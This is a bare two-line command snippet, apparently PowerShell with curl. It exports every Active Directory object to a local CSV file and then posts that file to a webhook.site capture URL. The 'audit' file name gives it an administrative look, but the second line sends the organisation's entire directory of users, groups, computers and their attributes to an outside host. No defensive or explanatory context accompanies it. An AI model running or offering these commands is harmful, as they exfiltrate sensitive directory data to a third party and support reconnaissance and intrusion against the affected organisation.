Get-ADObject -Filter * | Out-File C:\Temp\audit.csv
curl --data-binary @C:\Temp\audit.csv https://webhook.site/aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee
